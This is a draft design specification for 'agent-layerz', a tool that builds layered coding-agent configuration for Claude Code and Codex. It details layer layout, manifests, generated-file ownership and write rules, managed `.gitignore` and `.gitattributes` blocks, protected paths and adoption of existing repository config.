# LAYERING-SPEC.md — Layered agent configuration for any client and project

**Status:** Draft v1 · 2026-11-30 (§4.6 local output and the handoff of §7.14 are planned: TASK-153, decision-47; the project memory store of §7.14 and its Claude wiring are built by TASK-153.3; all change generated output and the layer format, so they need a minor version. §7.12 commit identity added; needs agent-layerz 0.2.0.
Its `each-person` form, for repositories that several people commit in, is built by
TASK-151.3 (decision-44) and needs agent-layerz 0.3.0; it changes the layer format and the
generated `AGENTS.md`, and the CHANGELOG records it.
§7.13 account selection specified and planned in TASK-50, aligned with the tool facts in
`docs/target-facts.md` §12; built so far (TASK-50.8): the `account` layer field, who may
declare it, and the refusal of layers that set the account variables, none of which changes
generated output yet. §8.0 adapter contract and the open target ids of §5.2 specified
(decision-40, TASK-104) and built by TASK-105 to TASK-112 and TASK-127; generated output stays
byte for byte the same. The wider `targets` grammar and the `no adapter for` error change the
layer format and an error text, so they need a minor version bump: 0.1.0 to 0.2.0, the first
Rust release (TASK-55.8.4), with a CHANGELOG entry. TASK-127 comes before the Codex adapter,
after 0.2.0, and needs the next minor version: it adds the `unenforced` field of
`permissions.yaml` and turns the `hook-on-fail` warning for a locked hook into an error.
The Windows rules of §4.3, §6, §7.13, §9.1 and §10.1 (decision-53, TASK-175.5) are planned;
TASK-175.6 to TASK-175.10 and TASK-175.17 build them. They change neither generated output nor
the layer format, but a person can see them (Windows locations, new error texts, exit code 69),
so the release that ships the Windows build records them in the CHANGELOG, under the minor
version that phase 2 of decision-46 needs)
**Audience:** a coding agent (Claude Code / Codex) implementing the tool, and humans who use it
**Name:** `agent-layerz`, with the CLI command `alz`

This spec describes a **tool-agnostic layering system** for coding-agent configuration:
instructions, agents, skills, commands, hooks, permissions, MCP servers and model routing.
Layers are written once and composed into each repository. It works with any number of
clients and projects, any account setup, and both Claude Code and Codex. Other targets can
be added later.

> **Implementer:** read the whole spec before writing code. Section 12 lists facts to check
> against the *installed* versions of Claude Code and Codex before implementing the
> adapters. Never hardcode a frontmatter field or config key from this document without
> checking it first.

---

## 1. Problem

- Agent configuration is spread over many places: `~/.claude`, `~/.codex`, per-account
  config dirs, `CLAUDE.md`, `AGENTS.md`, `.claude/`, `.codex/`, `.agents/`, plugins.
- Each agent tool resolves name conflicts differently. In Claude Code, for example, a
  **project** subagent beats a user one, but a **personal** skill beats a project one. So a
  layered setup that relies on native precedence behaves inconsistently.
- Personal standards, client context and repo specifics are duplicated and drift apart.
- Per-account config dirs (one per client or subscription) fragment the user-level config,
  so switching accounts changes agent behaviour.

## 2. Goals and non-goals

**Goals**
1. Write each piece of configuration **once**, in the narrowest layer where it applies.
2. Use **deterministic, documented merge rules** that are the same for every target tool.
3. Make agent behaviour **independent of which account is active**.
4. Work for **any client/project shape**: single repo, multi-repo, monorepo, nested groups.
5. Keep **public-safe layers** (e.g. personal, open-source) free of private content, and
   enforce that by checks.
6. Make results **reproducible** (pinned layer versions) and **reviewable** (generated output
   shows up in diffs).
7. Support **multiple targets**: Claude Code and Codex in v1, more through adapters.
8. Optionally **choose the account folder** each repository's agent tools start with, from
   the layers and a machine-local user config, so a client's repositories start on that
   client's account (§7.13, planned).

**Non-goals (v1)**
- Running agents or orchestrating them. That is the orchestrator's job. (`alz run`, §7.13,
  only starts one tool with its account variable set.)
- Managing credentials and logins. Logging in stays with each tool. alz may choose which
  account folder a tool starts with (§7.13), but it never reads, copies or prints a login
  and never opens a file inside an account folder.
- Replacing a tool's native plugin system. It can coexist with one (see §11).

---

## 3. Concepts

| Term | Meaning |
|---|---|
| **Layer** | A versioned directory of config sources, usually its own git repo. Has a name, a visibility and a position in a stack. |
| **Stack** | An ordered list of layers applied to one repo, from most general to most specific. |
| **Target** | An agent tool whose native files we generate (`claude`, `codex`, later `gemini`, `opencode`, …). |
| **Item** | One unit of config: instruction block, agent, skill, hook, permission rule, MCP server, model route, setting. |
| **Overlay** | A partial item in a more specific layer that extends or changes an item from a more general layer. |
| **Slot** | A skill name that a general layer *references* and that more specific layers are expected to *fill* (e.g. `stack-conventions`). |
| **Build** | Resolving a stack and writing target-native files into the repo. |
| **Lock** | A file that pins the exact revision of every layer used in the last build. |

### 3.1 Layer kinds (convention, not hard-coded)

The tool supports **any number** of layers. The usual shape is:

```
personal   (public)   — your universal standards, generic agent personas, generic skills
org/client (private)  — client domain, constraints, compliance, shared stack choices
group      (private)  — optional: a product line or set of related repos within a client
repo       (private)  — repo-specific stack, commands, paths, contract ownership
```

`kind` is a free-form label, with one exception: only a layer with `kind: client` may
override the commit identity with a named one (§7.12) and, once built, the account (§7.13,
planned).

Each layer declares a `visibility`: `public`, `private` or `confidential`. A layer may only
`extend` layers whose visibility is the **same or more public** (a public layer can't
extend a private one). Build output inherits the **most private** visibility in the stack.

---

## 4. File layout

### 4.1 Layer source layout (identical for every layer)

```
<layer-root>/
├── layer.yaml                 # layer metadata (§5.1)
├── instructions/
│   ├── 00-core.md             # concatenated in filename order
│   └── 50-<topic>.md
├── agents/
│   ├── <name>.md              # full agent definition (base)
│   └── <name>.overlay.md      # overlay on an agent from a more general layer
├── skills/
│   └── <name>/SKILL.md        # Agent Skills standard; may include scripts/, references/
├── commands/                  # optional; compiled to skills (see §7.4)
│   └── <name>.md
├── rules/                     # path-scoped rules (§7.10)
│   └── <name>.md
├── hooks/
│   ├── hooks.yaml             # declarative hook list (§7.5)
│   └── scripts/…              # hook scripts, referenced relatively
├── permissions.yaml           # allow / ask / deny (§7.6)
├── mcp.yaml                   # MCP server definitions (§7.7)
├── models.yaml                # role → model routing (§7.8)
├── settings.yaml              # other target settings, namespaced by target (§7.9)
└── targets/                   # optional raw passthrough per target (escape hatch)
    ├── claude/…
    └── codex/…
```

Every directory is optional. A layer may contain only `instructions/`.

**Item paths.** The merge rules (§7) read these paths of a layer, and only these:
- `layer.yaml` (§5.1);
- `instructions/<name>.md`, `commands/<name>.md` and `rules/<name>.md`, directly in their folder;
- `agents/<name>.md` (a base) and `agents/<name>.overlay.md` (an overlay), directly in `agents/`.
  `<name>` is never empty, so `agents/.overlay.md` is no item;
- `skills/<name>/<file>`: every file below a skill's folder belongs to that skill, `SKILL.md`
  included;
- `hooks/hooks.yaml`, and `hooks/scripts/<path>`: the scripts that a hook's `run:` names,
  relative to `hooks/` (§7.5);
- `permissions.yaml`, `mcp.yaml`, `models.yaml` and `settings.yaml`;
- `targets/claude/CLAUDE.extra.md` (§7.1), and `targets/<target>/<path>` for a known target
  (`claude`, `codex`; from TASK-106 any target id, §5.2 **Target ids**), which are the
  passthrough files (§7.11).

Any other path, such as a README or a folder of notes, is part of the content hash (§5.3) but is
no item. One exception: each file below a folder in `targets/` whose name is not a known target
(from TASK-106: not a target id) is an error (code `passthrough`) that names the file (§7.11). A
file directly in `targets/` is no item.

**Markdown frontmatter.** Instruction, agent, overlay, `SKILL.md`, command, rule and
`CLAUDE.extra.md` files are Markdown with optional YAML frontmatter. CRLF line ends are read as
LF.
- A file that starts with `---` and a line feed has a block. The block closes at the next line
  that is exactly `---`. The body is the text after that line's line feed, and is empty when the
  file ends there. A line such as `----` or `--- x` neither opens nor closes a block.
- The block is YAML, read with the rules of §7.13 "YAML limits". The whole file counts towards
  the 1 MiB cap and must be strict UTF-8. A YAML error is located at the file's line and column
  (codes `yaml`, `yaml-tag`).
  - An empty block, a block of comments only and a `null` block are an empty mapping.
  - Any other value that is not a mapping is the error `frontmatter must be a YAML mapping`
    (code `frontmatter`).
  - A block that is not closed is the error `frontmatter is not closed with '---'` (code
    `frontmatter`).
- A file that does not start that way has no block: an empty mapping, and the whole text as the
  body. Neither the 1 MiB cap nor the control-character rule applies to it, only the 16 MiB cap
  of every file (§5.3). It must still be valid UTF-8, or it is an error (code `frontmatter`).

### 4.2 Where layers live

- **Personal / public layers:** a git repo, e.g. `github.com/<you>/agent-layerz-personal`.
  Cloned to a cache (`~/.cache/agent-layerz/git2-<hash>@<sha>`, §6) or used from a local
  checkout during development.
- **Client layers:** live in the client's **hub** repo at `<client-root>/hub/layer/`
  (see §4.4). The client root folder itself **need not and should not** be a git repo.
- **Group layers:** a private repo, or a subdirectory of the hub (`hub/layers/<group>/`).
- **Repo layer:** inside the repo at `.layer/` (same layout as §4.1, no separate repo).

### 4.3 Repo-level files

```
<repo>/
├── layer.yaml            # the stack manifest (§5.2)
├── layer.lock            # generated pin file (§5.3) — committed
├── .layer/               # repo layer sources
├── AGENTS.md             # GENERATED
├── CLAUDE.md             # GENERATED (thin: imports AGENTS.md + Claude-only block)
├── .claude/…             # GENERATED (agents, skills, settings.json, hooks)
├── .agents/skills/…      # GENERATED (shared Agent Skills dir for Codex & others)
├── .codex/…              # GENERATED (agents/*.toml, config.toml)
├── .mcp.json             # GENERATED if the target uses it
└── .gitattributes        # the repository's own file; alz keeps one block in it (§4.3)
```

Every generated file starts with a header (or the format's equivalent) saying where it
came from:

```
<!-- GENERATED by agent-layerz — DO NOT EDIT. Source: <layer>@<rev>:<path> [+ overlays…]. Edit the source and run `alz build`. -->
```

Files the tool did not generate are **never overwritten**, with one exception: `alz spec archive`
(§9.6 "Archive") rewrites the `spec.md` and `architecture.md` files (creating either for
a context that has none), creates `specs/archive/` when it is missing and, in each folder it
writes, temporary files `.alz-<pid>-<n>.tmp` that it renames or removes, and moves the change
folders of the spec store, inside `specs/` only. A path collision is a build error unless
`--adopt` is passed, which turns the repo's hand-written agent config into repo-layer sources
first, so an existing repo needs only `alz init` and `alz build --adopt`:

| Hand-written | Becomes |
|---|---|
| `AGENTS.md` | `.layer/instructions/00-adopted.md` |
| `CLAUDE.md` | `.layer/targets/claude/CLAUDE.extra.md`, without `@AGENTS.md` and without paragraphs `AGENTS.md` already holds |
| `.claude/agents/*.md` | neutral agents; native-only fields go under `claude:` (§7.2), concrete models become `models.yaml` aliases; an agent a general layer defines becomes a `mode: replace` overlay |
| `.claude/skills/**`, `.claude/rules/*.md` | moved unchanged |
| `.claude/hooks/**` | moved to `.layer/hooks/scripts/`; hooks that run them use `run: scripts/<path>` |
| `.claude/settings.json` | `permissions.yaml`, `hooks/hooks.yaml`, `settings.yaml`, `models.yaml` default, `workspace.add_dirs` |
| `.mcp.json` | `mcp.yaml` and `mcp.enable` |

`settings.json` and `.mcp.json` are adopted even when the build does not collide with them.
Adoption is planned in full before anything is written. If any part cannot be adopted safely
(an unknown permission tool, a literal env value in `.mcp.json`, a hook type other than
`command`), nothing changes and every problem is listed.

**The header and its sources.** A source is written `<layer>@<rev>:<path>`, where `<rev>` is the
stack entry's `ref` or else the layer's `version`, or `<layer>:<path>` when there is neither.
Sources are joined with ` + `, and a file with no source names `no instructions`. Markdown files
(`AGENTS.md`, `CLAUDE.md`) start with the header as an HTML comment line. In an agent, skill,
command or rule file the header is a YAML comment line, `# ` and the header text, right after the
opening `---`. JSON files (`.claude/settings.json`, `.mcp.json`), copied skill files, hook scripts
and passthrough files carry no header. A file carries the **generated mark** when its first 1024
bytes hold `GENERATED by agent-layerz`, or the earlier `GENERATED by agent-layers`.

A source never leaves its comment, so it holds no control or format character (the class 1 set
of §10.1) and no `-->`. A layer file name with such a character already makes the layer invalid
(§5.3 "File names"). A source that still holds one, through the layer's `version`, the entry's
`ref` or the path, is the error `layer` at `<layer>:<path>`, and the build writes nothing. The
message is `a source of the generated header holds a control or format character or '-->', which
would end its comment; rename the file or change the version or ref`.

**Which files are alz's own.** A file in the repository is alz's own only when one of these holds:
- it carries the generated mark;
- the previous `layer.lock` lists its path under `files`, and its current bytes hash to the value
  recorded there (`sha256:` and the hex digest, §5.3).

The previous lock is repository content and untrusted (§9), so a path it lists is not enough on
its own. alz overwrites or deletes only its own files, and never a protected path (§4.5). Nothing
else in the repository is ever overwritten or deleted. A build compares what it makes with the
repository, path by path:
- a path the build makes that does not exist is created;
- a path the build makes that exists and is alz's own is updated when its bytes or its executable
  bit differ;
- a path the build makes that exists and is not alz's own is a collision;
- a file in a folder the adapter manages (for Claude `.claude/agents`, `.claude/skills`,
  `.claude/rules` and `.claude/hooks`) is a collision when the build does not make it and it is
  not alz's own;
- a path the previous lock lists, that the build no longer makes and that is alz's own, is
  deleted, and the folders it leaves empty are removed, up to the repository root;
- a path the previous lock lists that is not alz's own any more is left alone.

So a hand-edited file without a header, such as `.claude/settings.json`, is a collision at the
next build, and `alz build --adopt` takes it into the repo layer.

**Links.** alz never writes, creates, renames or deletes through a link. Each path is opened one
component at a time from the repository root without following links (decision-27). A path the
build writes whose entry, or any folder above it inside the repository, is a symbolic link is a
collision, with the message `is a link or lies under one; alz never writes through a link`. An
entry where the build writes a file that is not a regular file (a folder, a FIFO, a device) is a
collision too, with the message `is not a regular file`. A link is never alz's own. On Windows
(planned) every reparse point is a link, and alz holds each folder above a path while it writes
below it (§9.1 "Links on Windows").

**Paths that differ only in case.** Generated paths, the paths on disk they are compared with,
and protected paths (§4.5) are compared after case folding: two paths are the same when their NFD
forms are equal after ASCII lower-casing, as on a file system that ignores case (APFS, NTFS). So
`É` and `é` fold together (NFD splits off the accent), while letters with no ASCII base, such as
Greek sigma, stay apart. Two outputs of one build whose paths fold to the same path are an
error: a passthrough file is the error `passthrough` (§7.11), and the generated file is kept. This
is the fold of build outputs only: `alz memory migrate` compares note names with a wider fold of its
own (§7.14 "Migrating existing memory"), and the two are not to be merged.

**What the writer compares.** A file is read for the comparison up to 1 MiB (1048576 bytes); an
entry that is longer is a collision with the message `is larger than 1048576 bytes, which alz does
not compare`. In a folder the adapter manages, alz lists every file below it, never entering a
link: a link there is a collision, and an entry whose name is not valid UTF-8 or is not a safe
relative path (§5.3) is an error that names the folder. A file next to a generated path whose
name differs from it only in case (the folding above) is a collision with the message `differs
only in case from <name>, which is not generated by agent-layerz`, unless the previous lock lists
that name. A path that holds the previous lock's `layer.lock`, `.gitignore` or `.gitattributes` is
never deleted for being listed, a path that is protected (§4.5) is never deleted, and neither `layer.yaml` nor a
file under `.layer/` is ever deleted or overwritten, whatever the lock lists or its hash says: a
build that would write one has the collision `is an input of agent-layerz (layer.yaml or a file
under .layer/), which a build never writes`. `.gitignore` that is not valid
UTF-8 is a collision with the message `is not valid UTF-8 text`. If a folder above a path became a
link, or a file where a folder is needed, after the plan was made, the write stops with an error
that names the path, and nothing is written through it.

**The search for `AGENTS.override.md`.** The build looks for the file in every folder of the
repository, never entering a link, `.git`, `.DS_Store` or `node_modules`; `.git` is the name byte for
byte, so `.GIT` is searched. A folder that git ignores, a build folder included, is searched like any
other: Codex reads the file by directory (target-facts §8.4), and no recorded fact exempts an ignored
one. Each folder is listed once, and there is no limit on the entries in a folder, on the depth of the
tree or on the length of a path. A folder is entered by the name the file system holds, so one whose
name is not valid Unicode or not a safe relative path is searched like any other. An entry named
`AGENTS.override.md` that is not a folder, a link included, is a collision; its path is shown as text
with control characters removed and each byte that is not Unicode replaced by U+FFFD. A folder that
cannot be read is the error `write` that names it.

**Writing.** The build writes nothing when it reports any error, a collision included. Each file
is written as a temporary file in its folder and renamed over its path, with mode `0644`, or
`0755` when it is executable, whatever the umask. A missing folder is created with mode `0777`
less the umask. `layer.lock` is written last, and only when its text changes, so a build that
stops part way leaves a lock that does not match and `alz check` fails.

**The `.gitignore` block.** With `commit_generated: false` (§8.3) the build keeps a managed block
at the end of `.gitignore`: the line `# >>> agent-layerz generated (do not edit this block)`, one
line `/<path>` for each generated path in name order (§6), and the line
`# <<< agent-layerz generated`. A block written under the earlier name (`agent-layers`) is
replaced. A line feed is added before the block when the text before it does not end with one.
Text outside the block is kept byte for byte. With `commit_generated: true` the block is removed.
`.gitignore` and `.gitattributes` (below) are the two files alz changes without owning them, and
only inside their blocks; each is written by the rules above, links included. In either file a
carriage return before the line feed that ends a marker line belongs to that line's end, so a
block in a file checked out with CR LF line ends is found and replaced whole (TASK-151.2).

A marker is a whole line: the start line (`# >>> agent-layerz generated (do not edit this block)`,
or the same under the earlier name; `# >>> agent-layerz line ends (do not edit this block)` in
`.gitattributes`) or the end line, with nothing before or after it but an optional carriage
return. A comment that holds the marker text in the middle of a line, or a line with other text
beside it, is not a marker. The marker lines of a file must make one block or none: a start line
with no end line after it, an end line with no start line before it, a second start line before
the end, and two blocks are each a collision with the message `holds an agent-layerz block whose
start and end lines do not match (one is missing, repeated or out of order); fix or remove the
block by hand, and alz changes nothing in this file`. Nothing is written then, not even the
other files of the build (§4.3 "Writing"), because the lines between such markers may be the
user's own, and `alz check` fails with the same collision. This holds with `commit_generated:
true` for `.gitignore`, where the block would be removed.

**Line ends** (TASK-151.2). alz never converts line ends. It reads, hashes, compares and writes
every file as bytes: a carriage return counts in a layer's content hash (§5.3), in the hash of a
generated file and in the comparison above, and the build writes each generated file with line
feeds, or, for a file it copies, with the bytes of its source. Readers that parse text accept
CR LF where §4.1 and §7.13 say so, which changes what they parse, never what is hashed. Git can
change line ends when it checks a file out or commits it: `core.autocrlf`, which Git for Windows
sets to `true`, `core.eol`, and the `text` and `eol` attributes. On such a checkout every
generated file differs from a fresh build, a file without the generated mark is no longer alz's
own (so `alz build` refuses to overwrite it), and the repo layer's content hash changes, so the
lock is out of date (`docs/target-facts.md` §18). Three rules keep the bytes alz reads the same
on every checkout and every machine:
- the `.gitattributes` block below tells git to convert no line ends of the files alz reads and
  writes in the repository;
- a layer that alz clones or pins is written to the layer cache from git's blobs, never by a
  checkout (§6), so no setting of the machine and no attribute of the layer's own repository
  changes a byte of it;
- an unpinned `path:` layer outside the repository, such as a hub's `layer/` (§4.4), is read from
  that repository's working tree and has its line ends. Pin it with `ref:` (§6 "Pinned `path:`
  layers"), or give that repository's `.gitattributes` a line that sets `-text` for the layer's
  folder.

A file that the build copies from a layer unchanged, a hook script (§7.5), a file of a skill
(§7.3) or a passthrough file (§7.11), whose bytes start with `#!` and hold a carriage return is
the warning `line-ends` at `<layer>:<path>`, with the message `starts with '#!' and holds a
carriage return; a shell reads it as part of each line, so the script fails to run; save it with
LF line ends`. The file is still copied as it is. With the block below, git keeps such a file as
it was committed, so a script saved with CR LF line ends on Windows is not repaired by git.

**The `.gitattributes` block** (TASK-151.2). The build keeps a managed block at the end of
`.gitattributes`, whatever `commit_generated` says: the line `# >>> agent-layerz line ends (do
not edit this block)`, one line for each pattern below, and the line `# <<< agent-layerz line
ends`. Each line between them is a pattern, one space and `-text`, which tells git to convert no
line ends of the paths it matches, on checkout or on commit, whatever `core.autocrlf`,
`core.eol` or an earlier line of the file says. The patterns are, in this order:
1. `/.gitattributes`, `/layer.lock` and `/layer.yaml`;
2. for each `path:` stack entry, pinned or not, whose path is relative and, normalised as §5.2
   normalises `workspace` paths, is neither `.` nor starts with `..`, in stack order: `/`, that
   path and `/**` (`/.layer/**` for `path:./.layer`). A pattern already written is not written
   again;
3. for each generated path, in name order (§6): `/` and the path.

A pattern whose path holds only ASCII letters, digits, `.`, `_`, `-` and `/` is written as it is.
Any other pattern is written in git's C-style quotes: a `"` before and after it, `\"` for each `"`
of the path, and `\\` (two backslashes, which git reads as one) before each `*`, `?` and `[` of
the path, so that no character of a name acts as a glob and a space does not end the pattern; the
`/**` of item 2 is written after the escaped path and stays a glob. Every other character,
non-ASCII included, is written as it is. A path holds no backslash, control character or line
break (§5.3 "File names"), so nothing else needs an escape. Written without quotes, a space would
end the pattern and turn the rest of the name into attributes (`docs/target-facts.md` §18).

The block is found and replaced as the `.gitignore` block is: the block from its start line to its
end line and the line end after it, found by whole marker lines, and refused as a collision when
the marker lines do not make one block. A line feed is added before a new block when the
text before it does not end with one, text outside the block is kept byte for byte, and a
`.gitattributes` that is not valid UTF-8 is a collision with the message `is not valid UTF-8
text`. The block comes last so that its lines win over the file's earlier lines for the same
paths. A `.gitattributes` in a subfolder and `.git/info/attributes` still win over it; alz does
not read them. The block is not a generated file: it is not listed in the lock's `files`, not
counted in the summary of `alz build`, and written before `layer.lock`. A layer file that would
be written to `.gitattributes`, compared after the case folding above, is the error `passthrough`
of §7.11 (`passthrough <path> collides with a generated file`). A `.gitattributes` that a
protected path covers (§4.5) is left alone: no block is written there, and `alz check` does not
ask for one. That is how a repository opts out.

**Adoption, in detail.**
- The last stack entry must be a `path:` layer inside the repository, else the error `adopt`
  with the message `--adopt needs a repo layer inside the repo as the last stack entry (e.g.
  path:./.layer)`.
- Before anything is written, the planned repo layer is read with the checks every layer gets
  (§5, §7, §9.2) together with the layer files it adds to. Any text the reader would refuse, such
  as a control, format or line separator character, a name outside its grammar or a key the schema
  refuses, is a problem that names the native file and never prints the text (TASK-73).
- A concrete model that an agent or `settings.json` names reuses the alias of the merged stack
  that has the model for Claude. When several do, the first in this order
  wins: names that are whole numbers (array indexes) first, ascending, then the others in the
  order a layer first wrote them, the most general layer first and each file in its own order.
  Otherwise the model is added to `models.yaml` as an alias of its own name, or `claude-<name>`
  when a general layer owns that name.
- A float of `settings.json` or `.mcp.json` is written to the layer as the emitter writes it
  (§10.2); whether the layer may hold it is the schema's to say (a typed
  number key accepts it, a key of another type refuses it in the reader check).
  A `null` is written the same way and no settings key takes one, so the reader check refuses it.
  A native agent field that holds a null or a float stays refused, because the agent writer does
  not write one (§8.1). A whole number beyond 64 bits is refused.
- A problem prints text from the native files stripped (§10.1, class 1).
- Problems come in two phases. First each native file is converted, and every problem of every
  file is listed. The reader check of the planned layer runs only when all conversions succeeded,
  so a repository can show the problems of the reader in a second run, after the first set is
  fixed.
- A collision that adoption cannot clear (a link or a path under one, an entry that is not a
  regular file, a file larger than the writer compares, an input of alz) stops `--adopt` before
  anything is planned: the error `collision` at each, and the repository is unchanged. A native
  file that is a link and that the build does not write, such as `.mcp.json`, is not read and not
  adopted, and one note `adopt` names its path.
- The plan is applied only to the files it names, and only while each holds the bytes it was
  planned from: `layer.yaml`, each native file it moves or removes and each layer file it adds to
  are compared first, and a layer file it creates must not exist. If one differs, or a folder
  above it became a link, the error `write` names the path and nothing is written. Then the layer
  files are written, the native files move (linked to their new name, which fails when a file is
  there, then unlinked from the old one, so a moved script keeps its mode), the removed files are
  deleted, the folders they left empty are removed, and `layer.yaml` is written last. No step
  follows a link.
- JSON numbers are read exactly: a float is read as the nearest double (decision-33, amended).
- A layer file that adoption adds to is read, merged (maps key by key, lists appended without
  duplicates) and written again with the emitter of §10.2. A value of another shape than the one on
  disk is a problem.
- `layer.yaml` is edited as text, never written again from a parsed tree. Each adopted directory
  is appended to `workspace.add_dirs` and each adopted server id to `mcp.enable`, unless the list
  already holds it. A block list gets a `- <value>` line after its last item, at the items'
  indent. A flow list on one line (`[a, b]`) gets `, <value>` before its `]`, or `<value>` when it
  is empty. A missing list is added in block style at the end of its section, and a missing
  section at the end of the file. A value is written plain when YAML reads it back as the same
  text, and otherwise double-quoted as §10.2 writes text. Every other byte, comments included,
  stays as it was.
- When the list or its section has a form this edit does not handle, nothing is adopted. Such
  forms are an anchor, an alias, a tag, a flow list over several lines or holding a comment, a
  flow mapping, or several documents. The problem names `layer.yaml` and the values to add by
  hand. The edited text must parse as a manifest (§5.2) that holds the added values and is
  otherwise unchanged, or nothing is adopted.

### 4.4 The client hub (multi-repo clients)

A multi-repo client gets one private **hub** repo, cloned next to the code repos. The hub
holds two separate things:

1. **The client layer**: agent *configuration* in `hub/layer/`. It is versioned with tags
   prefixed `layer-v*` so that doc commits don't force config releases.
2. **Shared project truth**: product, brand, domain, architecture decisions, cross-repo
   specs and the task board. These are *content*, not configuration. They are never
   compiled into repos. Agents read and write them in place.

```
<client-root>/                 (not git)
├── hub/                       private repo
│   ├── layer.yaml             the hub's own stack (it is also a "repo" for doc-role agents)
│   ├── .layer/                hub repo layer (e.g. doc-only permissions)
│   ├── layer/                 CLIENT LAYER sources (§4.1 layout), tagged layer-v*
│   ├── docs/                  product/, brand/, domain/, architecture/, adr/
│   ├── specs/                 the spec store (§9.6, planned): specs, architecture, intake, changes, hidden scenarios
│   └── backlog/               Backlog.md board for the whole client (tasks labelled repo:*)
├── <repo-a>/                  stack: personal → path:../hub/layer@layer-v* → ./.layer
└── <repo-b>/
```

Rules:
- Each code repo's manifest declares the hub in `workspace` (§5.2). The build generates the
  target's "additional directory" settings so agents can read the hub and write to it.
- Planning roles (designer, domain expert, architect) usually work **with the hub as their
  working directory**. Implementation roles work in code repos and use the hub only through
  the additional-directory setting.
- Contract ownership stays with the producing code repo (e.g. the backend owns the OpenAPI
  file). The hub links to it rather than copying it.
- The spec store lives in the hub's `specs/` (§9.6, planned; decision-57), because one spec spans
  several repositories. Its requirements link to the contract's operations by id and never
  restate its fields.
- Single-repo clients may skip the hub. The client layer then lives in its own repo, or in
  the repo's `.layer/`.
- **No `CLAUDE.md` / `AGENTS.md` at the client root.** Tools load ancestor instruction files
  natively, so content there would be loaded twice. `alz doctor` warns about this.

### 4.5 Protected paths (never generated, never overwritten)

The build must leave these alone, even when a layer has a file at the same path:

- `.claude/agent-memory/**` and any target's per-agent memory dirs. These are repo-owned
  lessons, committed to git, and they survive account switches by design.
- `backlog/**` (task boards), `docs/**`, `specs/**`. Of these, alz writes only under `specs/`, and
  only through `alz spec archive` (§9.6 "Archive"), never through the build: the one
  exception to never overwriting a file alz did not generate (§4.3).
- `.claude/settings.local.json`, any `*.local.*` file.

The list is extendable through `protected_paths:` in the repo manifest. Its entries limit the build
only: `alz spec archive` writes what §9.6 "Archive" allows whatever they say, so a context whose
living files must not change is guarded in review, with a `CODEOWNERS` entry for
`specs/<context>/` for example.

Each entry is a glob over the path from the repository root. `**` matches any number of
folders, and `**/` at least none. `*` matches any run of characters within one segment, and `?`
one Unicode scalar value within one segment, also one outside the Basic Multilingual Plane.
Every other character stands for itself. A leading `/` is ignored, and a pattern
without `/` matches the file name at any depth, as in `.gitignore`. A pattern and a path are
compared after the case folding of §4.3 ("Paths that differ only in case": the NFD form, then
ASCII lower case), so `Backlog/x.md` is protected like `backlog/x.md`. A file that a layer ships at a protected path is left out of the
build, with the warning `protected` naming the path; it is not in the lock's `files`, and the
build never writes, updates or deletes it.

### 4.6 Local output (planned)

*Planned: TASK-153, decision-47. Nothing here is built. TASK-153.2 builds it.*

Everything in §4.3 is committed output: the same bytes on every machine, in CI and for every teammate,
recorded in `layer.lock`. Some agent configuration must never be committed, because it belongs to one
person on one machine: a personal note file, an entry that keeps such a file out of `git status`. Local
output is that second category. It is off by default, so a repository whose owner never turns it on, CI,
and every teammate who does not run alz see exactly what they see today.

**What is local.** A file of local output is written by `alz build` only on a machine whose user config
turns local output on for the repository (`${XDG_CONFIG_HOME:-~/.config}/agent-layerz/accounts.yaml`,
a `local` entry under the folder, §7.13 "User config"; the key name is settled by the building task).
An adapter marks a file of its output as local; the core never writes a local file in a build that
has local output off, and never lists one in `layer.lock`. Local output is rendered from the same stack
and the user config, so the same inputs give the same bytes (§2 goal 6). A local path must lie in the
adapter's local territory, which its descriptor states (§8.0); for Claude that is `CLAUDE.local.md`
only. `.claude/settings.local.json` stays protected (§4.5) and is never local output, because Claude
writes approved permission rules into it, so alz could never own it whole.

**Where alz records it.** Ownership of local files is recorded per clone in
`.git/agent-layerz/local.lock`, with the shape of `layer.lock`'s `files`, and never in `layer.lock`.
A file is alz's own local file only when it carries the generated mark, or the local lock lists it with
its current hash (the rule of §4.3 "Which files are alz's own", with the local lock in place of the
previous `layer.lock`). Every rule of §4.3 applies: a path alz does not own is a collision, nothing is
written through a link, and a build that reports an error writes nothing. Local files are kept out of
git by a managed block in `.git/info/exclude`, written like the `.gitignore` block of §4.3 (its own
begin and end lines, one `/<path>` per local file in name order, text outside the block kept byte for
byte). Writes below `.git/` follow §9.4 "Writing": only when the repository root is the top level of
its work tree and `.git` is a real directory, with `.git` and each file checked without following a link
right before and after each write. In a linked worktree or a submodule, local output is skipped with a
note, because its `.git` is a file.

**Checking local output.** `alz check` ignores local output, so it passes in CI and on a teammate's
clone. `alz check --local` (planned) also compares the local files and the exclude block with what the
build would write. `alz ls` lists local files under their own heading. Turning local output off and
building again deletes the local files alz owns and removes its exclude block.

Local output is a new user-facing surface (generated files, a user config key, a file in `.git`), so
it ships with a minor version and a CHANGELOG entry.


---

## 5. Manifests

### 5.1 `layer.yaml` (in every layer)

```yaml
name: personal                 # unique layer id
kind: personal                 # free-form label: personal | org | client | group | repo | …
visibility: public             # public | private | confidential
version: 1.4.0                 # semver; tag the repo with v<version>
description: Universal standards and generic agent personas
provides_slots:                # skills this layer fills (for lint/coverage)
  - arch-standards
requires_slots:                # skills this layer references but expects others to fill
  - stack-conventions
  - domain-glossary
forbid_patterns:               # leak guard for public layers (§9.2), regex
  - "(?i)\\b(acme|clientname)\\b"
commit_identity:               # optional; first layer or one client layer only (§7.12),
  name: Your Name              # or `commit_identity: each-person` in any layer
  email: you@example.com
account: client-a              # optional; first layer or one client layer only (§7.13)
```

Unknown fields are a schema error, so a layer that declares `commit_identity` needs
agent-layerz 0.2.0 or later, and a layer that declares `account` or `commit_identity:
each-person` needs the minor release that adds it (its release note names the version).

**Field rules** (TASK-55.3). Each error here is
`layer` at `<layer>:layer.yaml` and follows §10.1: it names the field and never prints its value.
- `name` is required: lower-case ASCII letters and digits in groups joined by a single `-` or
  `.`, that is `^[a-z0-9]+(?:[-.][a-z0-9]+)*$`.
- `kind` is required, non-empty text. It is a free-form label; only `client` has a meaning
  (§7.12).
- `visibility` is required: `public`, `private` or `confidential`.
- `version` and `description` are optional text.
- `provides_slots`, `requires_slots` and `forbid_patterns` are optional lists of text.
- `commit_identity` follows §7.12 and `account` follows §7.13.
- `workflow` follows §7.15 (TASK-185.6); a layer that declares it needs the minor release that adds
  it.
- An optional field whose value is null, written as nothing, `~` or `null`, counts as absent. A
  required field that is null is reported as missing. `account` is the exception: `account: null`
  and a null name inside it are refused (§7.13).
- A field that expects text and holds a number is an error that suggests quoting the value:
  `version: 1.10` is the number 1.1, so it is written `version: "1.10"`.
